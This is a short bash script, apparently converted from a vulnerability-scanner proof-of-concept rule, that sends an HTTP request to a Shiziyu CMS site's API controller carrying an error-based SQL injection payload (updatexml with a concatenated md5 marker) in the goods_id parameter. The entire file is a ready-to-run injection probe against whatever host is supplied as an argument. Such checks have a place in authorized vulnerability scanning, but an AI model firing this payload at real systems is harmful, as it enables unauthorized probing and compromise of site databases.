#!/bin/bash
# Converted from pocs\shiziyu-cms-apicontroller-sqli.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php?s=api/goods_detail&goods_id=1%20and%20updatexml(1,concat(0x7e,md5($rand),0x7e),1)"
